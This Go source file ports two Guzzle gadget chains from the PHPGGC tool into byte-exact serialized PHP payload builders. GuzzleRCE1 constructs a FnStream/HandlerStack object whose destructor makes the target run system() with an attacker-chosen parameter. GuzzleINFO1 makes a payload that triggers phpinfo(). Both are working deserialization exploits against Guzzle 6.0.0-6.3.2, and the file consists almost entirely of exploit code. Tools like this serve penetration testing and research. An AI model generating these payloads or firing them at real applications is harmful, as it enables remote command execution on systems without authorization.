package php

// This file ports the gadget chains in phpggc/gadgetchains/Guzzle/.
// Each function returns bytes byte-identical to phpggc's CLI output for
// the same chain id and parameters. See README.md for the catalog.

// GuzzleRCE1 builds the Guzzle 6.0.0-6.3.2 chain by cfreal:
// FnStream::__destruct fires close() -> HandlerStack::resolve which
// resolves to system(parameter). Vector: __destruct.
func GuzzleRCE1(function, parameter string) []byte {
	handlerStack := Object(
		phpClass("Guzzle.HandlerStack"),
		Priv(phpClass("Guzzle.HandlerStack"), phpProp("handler"), Str(parameter)),
		Priv(phpClass("Guzzle.HandlerStack"), phpProp("stack"), ArrayOf(
			Entry(Int(0), ArrayOf(Entry(Int(0), Str(function)))),
		)),
		Priv(phpClass("Guzzle.HandlerStack"), phpProp("cached"), Bool(false)),
	)

	return Dump(Object(
		phpClass("Guzzle.FnStream"),
		Priv(phpClass("Guzzle.FnStream"), phpProp("methods"), ArrayOf(
			Entry(Str(phpFunc("close")), ArrayOf(
				Entry(Int(0), handlerStack),
				Entry(Int(1), Str(phpFunc("resolve"))),
			)),
		)),
		Pub(phpProp("_fn_close"), ArrayOf(
			Entry(Int(0), Ref(4)),
			Entry(Int(1), Str(phpFunc("resolve"))),
		)),
	))
}

// GuzzleINFO1 builds the Guzzle 6.0.0-6.3.2 PHPInfo chain by cfreal:
// FnStream::__destruct fires phpinfo() via the _fn_close hook. No
// parameters; the chain is fixed-shape.
func GuzzleINFO1() []byte {
	return Dump(Object(
		phpClass("Guzzle.FnStream"),
		Pub(phpProp("_fn_close"), Str(phpFunc("phpinfo"))),
	))
}
